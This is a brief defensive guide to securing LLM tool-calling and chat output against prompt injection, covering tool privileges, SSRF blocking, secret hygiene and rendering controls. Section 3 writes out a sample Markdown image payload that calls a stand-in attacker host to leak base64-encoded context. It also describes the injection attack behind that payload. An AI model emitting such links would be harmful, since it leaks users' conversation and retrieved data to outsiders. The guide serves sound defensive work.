# LLM Tool-Calling, Secret & Output Exfiltration Guardrails

When an LLM has tools or its output is rendered in a browser, a single injected instruction can trigger unauthorized API calls or exfiltrate sensitive context.

## 1. Tool-Use Privilege & Argument Validation
- **Least privilege:** Expose only task-specific tools; avoid generic `run_sql`, `exec_shell`, or unconstrained `http_fetch` tools.
- **Server-side auth & IDOR defense:** Tool handlers must read `userId` / `organizationId` from the verified auth session—never accept `ownerId` or `role` as an LLM-supplied parameter.
- **Strict schema & SSRF checks:** Validate tool inputs with strict schemas (Zod/Pydantic), allowlist external domains if web fetch is enabled, and block private/metadata IP ranges (`127.0.0.1`, `169.254.169.254`, `10.0.0.0/8`).
- **Human-in-the-loop (HITL):** Require an explicit UI confirmation step from the user (showing the exact target and payload) before state-changing, financial, or outbound communication actions.

## 2. System Prompt Secret Hygiene
- **Rule:** Never place API keys, database credentials, webhook secrets, or internal admin URLs in a system prompt.
- Treat system prompts as potentially extractable by users; keep credentials exclusively in server-side tool execution code.

## 3. Prevent Markdown / Image Data Exfiltration & Output Sinks
- **Markdown exfiltration vector:** An injected prompt tricks the model into outputting `![t](https://evil.example/log?secret=<BASE64_CONTEXT>)`; when the UI renders Markdown, the browser automatically fires a `GET` request leaking conversation/RAG data.
- **Defense:**
  - Strip or block untrusted external images (`<img>` / Markdown `![]()`) and auto-unfurling links in AI chat responses, or proxy/allowlist only verified media origins.
  - Enforce a strict `Content-Security-Policy` (`img-src 'self' data:; connect-src 'self'`) so unapproved external requests are blocked by the browser.
  - Sanitize rendered HTML/Markdown with DOMPurify and treat LLM output as untrusted before passing to SQL (parameterized), JSON parsers, or downstream APIs.
